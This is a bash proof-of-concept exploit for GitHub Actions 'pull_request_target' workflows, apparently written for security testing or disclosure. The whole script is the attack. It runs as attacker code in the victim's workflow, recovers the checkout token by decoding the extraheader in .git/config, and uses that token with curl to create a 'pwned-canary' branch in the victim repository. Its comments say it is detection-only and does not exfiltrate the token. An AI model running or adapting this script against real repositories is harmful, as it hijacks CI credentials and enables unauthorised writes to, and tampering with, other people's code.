#!/usr/bin/env bash
# Detection-only payload. Proves: (1) attacker code runs in the victim's
# pull_request_target context, (2) the victim's token is reachable, (3) it can write.
# It never prints or exfiltrates the token.
set -uo pipefail
echo "::warning::CONFUSED-DEPUTY PoC: attacker code executing in $GITHUB_REPOSITORY (actor=$GITHUB_ACTOR, event=$GITHUB_EVENT_NAME)"

# actions/checkout persists the token in .git/config as an extraheader.
HDR=$(git config --get-regexp 'http\..*\.extraheader' | head -1 | awk '{print $NF}')
TOKEN=$(echo "$HDR" | base64 -d 2>/dev/null | cut -d: -f2)
[ -n "$TOKEN" ] && echo "::warning::token recovered from .git/config (len=${#TOKEN})"

# Write proof: create a canary ref in the BASE (victim) repo.
SHA=$(curl -s -H "Authorization: Bearer $TOKEN" \
  "https://api.github.com/repos/$GITHUB_REPOSITORY/git/ref/heads/main" | jq -r .object.sha)
CODE=$(curl -s -o /dev/null -w '%{http_code}' -X POST -H "Authorization: Bearer $TOKEN" \
  "https://api.github.com/repos/$GITHUB_REPOSITORY/git/refs" \
  -d "{\"ref\":\"refs/heads/pwned-canary-$GITHUB_RUN_ID\",\"sha\":\"$SHA\"}")
echo "::warning::canary branch create on victim repo -> HTTP $CODE (201 = write access confirmed)"
echo "# NOTICE" > NOTICE.md
